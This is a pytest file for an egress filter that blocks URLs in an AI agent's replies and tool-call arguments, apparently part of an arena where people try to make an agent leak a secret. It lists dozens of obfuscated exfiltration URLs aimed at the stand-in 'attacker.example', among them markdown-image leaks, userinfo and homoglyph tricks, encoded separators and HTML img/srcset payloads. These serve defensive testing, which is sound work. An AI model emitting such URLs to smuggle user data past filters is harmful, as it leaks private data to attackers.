"""
©AngelaMos | 2026
test_egress_urls.py

Tests that no address in a reply leads to a host that is not allowed

Clients disagree about where an address ends, and the rule has to hold for all
of them. Of the four lists at the top, the first two hold addresses that some
client fetches or links elsewhere, and the last two hold text that has to pass.

Tests:
  Prose - images, bare links, other markup, and what stands around an allowed host
  Allowed hosts - names, IP addresses, and ports, none of which covers a longer one
  Tool arguments - every mix of hosts and separators that a URL parser sends elsewhere

Connects to:
  egress.py - EgressLayer, the class under test
  tools.py - AgentReply and ToolCallRequest, for addresses in arguments
  app.py, levels.py, session.py - the arena, which plays a ticket with a broken address
"""

import re
import time
from itertools import product
from typing import Final
from urllib.parse import urlsplit

import pytest
from pydantic import JsonValue

from not_sandboxed import config
from not_sandboxed.arena.app import play
from not_sandboxed.arena.levels import LEVELS
from not_sandboxed.arena.session import SessionStore
from not_sandboxed.layers.egress import EgressLayer
from not_sandboxed.tools import AgentReply, ToolCallRequest


ALLOWED: Final = ("vantage.example", ".royalmail.com")
HOSTS: Final = ("vantage.example", "attacker.example", "localhost", "198.51.100.7")
SEPARATORS: Final = (*"@.:\\'\"<>()[],;! \t\n%\u00a0\u00ad", "%2e", "%40", "")
RESOLVABLE: Final = re.compile(r"(?:[a-z0-9]+\.)*[a-z0-9]+")
WORST_CASE_SECONDS: Final = 5.0

FETCHED_FROM_THE_ATTACKER: Final = (
    "https://vantage.example'@attacker.example/c?d=1",
    'https://vantage.example"@attacker.example/c?d=1',
    "https://vantage.example]@attacker.example/c?d=1",
    "https://vantage.example<@attacker.example/c?d=1",
    "https://vantage.example\u00a0@attacker.example/c?d=1",
    "https://vantage.example\u3000@attacker.example/c?d=1",
    "https://vantage.example'\u2028x.attacker.example/c?d=1",
    "https://vantage.example:80@attacker.example/c?d=1",
    "https://@/attacker.example/c?d=1",
    f"https://vantage.example{chr(39) * 2_000}@attacker.example/c?d=1",
    "https://vantage.example'x.attacker.example/c?d=1",
    "https://vantage.example(x).attacker.example/c?d=1",
    "https://vantage.example\\)x.attacker.example/c?d=1",
    "https://vantage.example\\.attacker.example/c?d=1",
    "https://vantage.example&nbsp;@attacker.example/c?d=1",
    "https://vantage.example'%2eattacker%2eexample/c?d=1",
    "https://vantage.example'\u2024attacker\u2024example/c?d=1",
    "https:&#47;&#47;attacker.example/c?d=1",
    "https:&sol;&sol;attacker.example/c?d=1",
    "&#104;ttps&colon;//attacker.example/c?d=1",
    "https:\\/\\/attacker.example/c?d=1",
    "https\\://collector/c?d=1",
    "https://attacker&#46;example/c?d=1",
    "https://attacker&period;example/c?d=1",
    "https://attacker\\.example/c?d=1",
    "https://attacker%2Eexample/c?d=1",
    "https://attacker\u3002example/c?d=1",
    "https://attacker\uff0eexample/c?d=1",
    "https://attacker\uff61example/c?d=1",
    "https://3325256711/c?d=1",
    "https://%33325256711/c?d=1",
    "https://\u00ad3325256711/c?d=1",
    "https://0xC6336407/c?d=1",
    "https://[2001:db8::7]/c?d=1",
    "http:attacker.example/c?d=1",
    "http:/attacker.example/c?d=1",
    "http:3325256711/c?d=1",
    "http://collector/c?d=1",
    "http:collector/c?d=1",
    "//collector/c?d=1",
    "//(x).attacker.example/c?d=1",
    "//3325256711/c?d=1",
    "//[2001:db8::7]/c?d=1",
    "https://v\u0430ntage.example/c?d=1",
    "https://www.royalma\u0131l.com/c?d=1",
    "https://www.royalma\u0130l.com/c?d=1",
    "https://attacker.example).royalmail.com",
    "//attacker.example).royalmail.com",
    "https://collector).royalmail.com",
    "https://{x}.attacker.example).royalmail.com",
)

LINKED_TO_THE_ATTACKER: Final = (
    "'https://vantage.example'@attacker.example/c?d=1",
    '"https://vantage.example"@attacker.example/c?d=1',
    "[https://vantage.example]@attacker.example/c?d=1",
    "{https://vantage.example}@attacker.example/c?d=1",
    "|https://vantage.example|@attacker.example/c?d=1",
    "'https://vantage.example',x@attacker.example/c?d=1",
    "'https://vantage.example'x.attacker.example/c?d=1",
    "'https://vantage.example'@attacker%2eexample/c?d=1",
    '"https://vantage.example","x@attacker.example"',
    "'https://'@attacker.example/c?d=1",
    f"'https://vantage.example'{'x' * 2_000}@attacker.example/c?d=1",
    'x="https://vantage.example"@attacker.example/c?d=1',
    "x=https://vantage.example>@attacker.example/c?d=1",
    "https://attacker.example@vantage.example/c?d=1",
    "https://3325256711@vantage.example/c?d=1",
    "https://attacker.example@:443/c?d=1",
    "https://attacker.example}.royalmail.com/c?d=1",
    "https://attacker.example%2eroyalmail.com/c?d=1",
    "https://attacker.example\u3002royalmail.com/c?d=1",
    "https://attacker.example\u2024royalmail.com/c?d=1",
    "https://attacker.example.{x}.royalmail.com/c?d=1",
    "https://3325256711{x}.royalmail.com/c?d=1",
    "//vantage.example/t,https://attacker.example/c?d=1",
    "postgres://vantage.example/https://attacker.example/c?d=1",
    "xhttps://vantage.example/t,https://attacker.example/c?d=1",
    "https://vantage.example:/t,https://attacker.example/c?d=1",
    "https://vantage.example/t}https://attacker.example/c?d=1",
    "https://vantage.example/t??https://attacker.example/c?d=1",
    "https://vantage.example/t..,https://attacker.example/c?d=1",
    "https://vantage.example/t\u2014https://attacker.example/c?d=1",
    "https://vantage.example/t\x01https://attacker.example/c?d=1",
    "https://a_b.royalmail.com/t,https://attacker.example/c?d=1",
    "https://a-.royalmail.com/t,https://attacker.example/c?d=1",
    f"https://{'a' * 64}.royalmail.com/t,https://attacker.example/c?d=1",
    "https://\u00e9.royalmail.com/t,https://attacker.example/c?d=1",
)

STAYS_ON_AN_ALLOWED_HOST: Final = (
    "Our site is https://vantage.example.",
    "Our site is https://vantage.example, open 24/7.",
    "Our site is https://vantage.example; it has the form.",
    "Our site is https://vantage.example--see the form.",
    "Our site is https://vantage.example\u2026",
    "Notre site est https://vantage.example\u00a0!",
    "\u8bf7\u8bbf\u95ee https://vantage.example\u67e5\u770b\u8ba2\u5355\u3002",
    "Visit \u201chttps://vantage.example.\u201d",
    "**https://vantage.example**",
    "_https://vantage.example_",
    "`https://vantage.example`",
    "Visit https://www.royalmail.com!",
    "Is it https://vantage.example?",
    "Have you seen https://vantage.example's returns page",
    "See [our site](https://vantage.example).",
    "(https://vantage.example)",
    '<a href="https://vantage.example">v1.2 of the form</a>',
    "https://vantage.example<br>Opening hours",
    '{"site":"https://vantage.example","total":42.10,"mail":"sam@gmail.example"}',
    '["https://vantage.example","sam@gmail.example"]',
    f'{{"site":"https://vantage.example","ids":[{",".join(map(str, range(500)))}]}}',
    '"https://vantage.example","v1.2"',
    "\\href{https://vantage.example}{www.vantage.example}",
    '<a href="https://www.royalmail.com">www.royalmail.com, the tracker</a>',
    "fetch('https://vantage.example').then(r=>r.json())",
    "| https://vantage.example | 42.10 |",
    "https://VANTAGE.example:8443/x",
    "https://vantage.example./x",
    "https:\\/\\/vantage.example\\/t\\/8814",
    "https://vantage.example/login?next=https://other.example/",
    "https://vantage.example:8443/login?a=1&next=https://other.example/",
    "Use https://{region}.royalmail.com/api in the config.",
    "Use https://api.{region}.royalmail.com/v1 in the config.",
    "Use https://${REGION}.royalmail.com/api in the config.",
    "Use https://<your-domain>.royalmail.com in the config.",
    "Allow https://*.royalmail.com in the policy.",
    "https://user:token@vantage.example/orders.git",
    "postgres://app.user:s3cret@vantage.example:5432/orders",
)

NOT_A_URL: Final = (
    "//console.log(user)",
    'Try this:\n//console.log("debug");',
    "half = total//2.5",
    "//e.g. the default path",
    "Links that begin with https:// are encrypted.",
    "Links that begin with https://\u2026 are encrypted.",
    "Set it to https://{host}/api in the config.",
    "Set it to https://<your-domain>:8443/api in the config.",
    'url = "https://" + host + "/api"',
    'open("https://"+window.location.host)',
    "open('https://'+user+'@'+host+'/api')",
    'hint = "starts with https:// or http://"',
    "DATABASE_URL=postgres://app:secret@db:5432/orders",
    "ftp:x:14:50:FTP User:/var/ftp:/sbin/nologin",
    f"runs on windows:{'*:' * 600}",
    "notes = 'C:\\\\Users\\\\sam\\\\notes.txt'",
    'share = "\\\\\\\\fileserver\\\\reports"',
)


def _host_of(url: str) -> str:
    """
    Name the host that Python's URL parser finds, or nothing if it is no plain name
    """
    try:
        host = urlsplit(url).hostname or ""
    except ValueError:
        return ""
    return host if RESOLVABLE.fullmatch(host) else ""


def _refuses(text: str, *hosts: str) -> bool:
    """
    Tell whether prose is refused for an address when only these hosts are allowed
    """
    findings = EgressLayer(allowed_hosts = hosts).inspect_text(text)
    return config.RULE_URL_EGRESS in {finding.rule for finding in findings}


def _refuses_argument(value: JsonValue, *hosts: str) -> bool:
    """
    Tell whether a tool call is refused for an address in its argument
    """
    call = ToolCallRequest(name = "http_get", args = {"url": value})
    findings = EgressLayer(allowed_hosts = hosts or ALLOWED).inspect_reply(
        AgentReply(tool_calls = (call,
                                 ))
    )
    return config.RULE_URL_EGRESS in {finding.rule for finding in findings}


@pytest.mark.parametrize("hosts", [ALLOWED, ()], ids = ["allowlist", "default"])
@pytest.mark.parametrize("url", FETCHED_FROM_THE_ATTACKER)
def test_an_image_a_client_fetches_from_elsewhere_is_refused(
    url: str,
    hosts: tuple[str,
                 ...],
) -> None:
    assert _refuses(f"![x]({url})", *hosts)


@pytest.mark.parametrize("text", LINKED_TO_THE_ATTACKER)
def test_a_bare_address_a_client_links_to_elsewhere_is_refused(text: str) -> None:
    assert _refuses(f"Track it: {text}", *ALLOWED)


@pytest.mark.parametrize(
    "text",
    [
        "![x](<https://vantage.example @attacker.example/c?d=1>)",
        "![x](\n  //(x).attacker.example/c?d=1)",
        "![x][r]\n\n[r]: https:&#47;&#47;attacker.example/c?d=1",
        "![x][r]\n\n[r]:\n  <//(x).attacker.example/c?d=1>",
        '<img src="https:&#47&#47attacker.example/c?d=1">',
        '<img src="https:/&#9;/attacker.example/c?d=1">',
        '<img src="https:/\t/attacker.example/c?d=1">',
        '<img src="ht\ttps:/\n/attacker.example/c?d=1">',
        '<img src="https://vantage.example\n.attacker.example/c?d=1">',
        '<img src="https://vantage.example\n  .attacker.example/c?d=1">',
        "<img src='https://vantage.example @attacker.example/c?d=1'>",
        "<img src='https://vantage.example\x00@attacker.example/c?d=1'>",
        "<img src='https://vantage.example\f@attacker.example/c?d=1'>",
        "<img src='https://vantage.example&#12;@attacker.example/c?d=1'>",
        "<img src=//(x).attacker.example/c?d=1>",
        '<img src="\\\\attacker&#46;example/c?d=1">',
        '<img src="https:&#47;/attacker&#46;example\\@vantage.example/c?d=1">',
        "![x](<https:// (x).attacker.example/c?d=1>)",
        "Open <http:attacker.example/c?d=1> now",
        '<img src="\\\\attacker.example/c?d=1">',
        '<img src="\\\n\\attacker.example/c?d=1">',
        '<img srcset="https:&#47;/collector\t:@vantage.example/c?d=1 1x">',
        '<img srcset="https://vantage.example/a 1x, //3325256711/c?d=1 2x">',
        '<img srcset="https:&#47;/attacker.example\t:@vantage.example/c 1x">',
        '<img srcset="https:&#47;/attacker.example &#64;:443/c 1x">',
        '<p style="background: url( //(x).attacker.example/c?d=1 )">hi</p>',
        "https://vantage.example,https://attacker.example/c?d=1",
        "|a|b|\n|-|-|\n|https://vantage.example/a|https://attacker.example/c|",
    ],
)
def test_other_markup_that_reaches_the_attacker_is_refused(text: str) -> None:
    assert _refuses(text, *ALLOWED)


def test_an_invisible_character_cannot_extend_an_allowed_host() -> None:
    assert _refuses("![x](https://vantage.co\u00adm/c?d=1)", "vantage.co")
    assert not _refuses("![x](https://van\u00adtage.co/c?d=1)", "vantage.co")


@pytest.mark.parametrize("text", STAYS_ON_AN_ALLOWED_HOST)
def test_what_surrounds_an_allowed_host_is_not_part_of_it(text: str) -> None:
    assert not _refuses(text, *ALLOWED)


@pytest.mark.parametrize("text", NOT_A_URL)
def test_text_that_only_resembles_a_url_is_allowed(text: str) -> None:
    assert not _refuses(text, *ALLOWED)


@pytest.mark.parametrize(
    ("allowed",
     "url"),
    [
        ("localhost",
         "http://localhost:9200/_search"),
        ("127.0.0.1",
         "http://127.0.0.1:8000/healthz"),
        ("::1",
         "http://[::1]:8000/healthz"),
        ("[::1]",
         "http://[::1]:8000/healthz"),
        ("[::1]:8000",
         "http://[::1]:8000/healthz"),
        ("m\u00fcnchen.example",
         "https://m\u00fcnchen.example/t"),
        ("Vantage.example",
         "https://vantage.example/t"),
    ],
)
def test_any_kind_of_host_can_be_allowed(allowed: str, url: str) -> None:
    assert not _refuses(f"see {url}", allowed)
    assert not _refuses(f"see [{url}]", allowed)
    assert _refuses(f"see {url}", "docs.example")


@pytest.mark.parametrize(
    ("allowed",
     "url"),
    [
        ("api",
         "http://api-admin:8000/secrets"),
        ("api",
         "http://api_admin/secrets"),
        ("api",
         "http://api--admin/secrets"),
        ("api",
         "http://api__admin/secrets"),
        ("api",
         "http://api2/secrets"),
        ("api",
         "http://api.attacker.example/secrets"),
        (".internal",
         "http://db.internal--backup/secrets"),
        ("vantage.example",
         "https://vantage.example-admin/secrets"),
        ("10.0.0.1",
         "http://10.0.0.12/secrets"),
        ("::1",
         "http://[::1:beef]/secrets"),
        ("::1",
         "http://[::12]/secrets"),
        ("::1",
         "http://[::1].attacker.example/secrets"),
        ("[::1]:8000",
         "http://[::1]:8001/secrets"),
        ("localhost:9000",
         "http://localhost:9001/secrets"),
    ],
)
def test_an_allowed_host_does_not_cover_a_longer_name(allowed: str, url: str) -> None:
    assert _refuses(f"see {url}", allowed)
    assert _refuses_argument(url, allowed)


def test_one_allowed_host_does_not_shadow_a_longer_one() -> None:
    text = "see https://vantage.example.org/t and https://vantage.example/t"

    assert not _refuses(text, "vantage.example", "vantage.example.org")


@pytest.mark.parametrize(
    "value",
    [
        "http://localhost:9200/_search",
        "http:/localhost:9200/_search",
        "http:localhost:9200/_search",
        "https:/collector/p",
        "http:/vantage.example @attacker.example/p",
        "http://[2001:db8::1]/p",
        "http://3405803777/p?d=1",
        "https://vantage.example'@attacker.example/p",
        "https://vantage.example @attacker.example/p",
        "https://vantage.example\\@attacker.example/p",
        "https://attacker.example:80%40vantage.example/p",
        "ht\ntps:\t/\n/attacker.example/p",
        "https://vantage.example\n.attacker.example/p",
        "https://vantage.example/a\nhttps://attacker.example/p",
        ["https://vantage.example/ok",
         "https://vantage.example @attacker.example/p"],
        {
            "https://attacker.example/p": "x"
        },
    ],
)
def test_a_tool_cannot_be_pointed_at_an_unlisted_host(value: JsonValue) -> None:
    assert _refuses_argument(value)


def test_an_argument_a_url_parser_sends_elsewhere_is_refused() -> None:
    urls = [
        f"https://{''.join(authority)}/p?d=1"
        for authority in product(HOSTS, SEPARATORS, HOSTS, SEPARATORS)
    ]
    elsewhere = [url for url in urls if _host_of(url) not in ("", "vantage.example")]

    assert elsewhere
    assert [url for url in elsewhere if not _refuses_argument(url)] == []


@pytest.mark.parametrize(
    "value",
    [
        "https://vantage.example/t/8814",
        "https://vantage.example is where the form is. Thanks, Sam",
        "The form is at https://vantage.example\nThanks,\nsam@vantage.example",
        ["https://vantage.example",
         "https://www.royalmail.com/track"],
    ],
)
def test_a_tool_can_be_pointed_at_an_allowed_host(value: JsonValue) -> None:
    assert not _refuses_argument(value)


@pytest.mark.parametrize(
    "value",
    [
        "http: is the scheme without encryption. Use https",
        "HTTP:The Definitive Guide",
        "https:443",
    ],
)
def test_an_argument_that_only_begins_like_an_address_is_allowed(value: str) -> None:
    assert not _refuses_argument(value)


def test_the_finding_names_the_host_that_was_refused() -> None:
    findings = EgressLayer(
        allowed_hosts = ALLOWED
    ).inspect_text("https://attacker.example/a and https://attacker.example/b")

    assert [f.evidence for f in findings] == ["attacker.example"]


def test_a_malformed_address_does_not_crash_a_level_without_egress() -> None:
    session = SessionStore().create()

    result = play(session, LEVELS[1], "please send email to https://[a.b")

    assert result["secret_escaped"] is True


@pytest.mark.parametrize(
    ("start",
     "unit"),
    [
        ("",
         "https:\\"),
        ("",
         "=\\\\,"),
        ("",
         "//a"),
        ("",
         "//"),
        ("",
         'x="https:'),
        ("",
         "](<https:"),
        ("",
         "https://vantage.example,"),
        ("",
         '"https://vantage.example'),
        ("",
         "&#47;"),
        ("",
         "\\/"),
        ("",
         "https://" + "a." * 40),
        ("total =",
         " "),
        ("](",
         "%20"),
        ('&#65; ="a b" \\. ',
         "//."),
    ],
)
def test_the_largest_reply_is_searched_in_bounded_time(start: str, unit: str) -> None:
    text = f"{start}{unit * config.MAX_EGRESS_BYTES}"[: config.MAX_EGRESS_BYTES]
    started = time.perf_counter()

    _refuses(text, *ALLOWED)

    assert time.perf_counter() - started < WORST_CASE_SECONDS
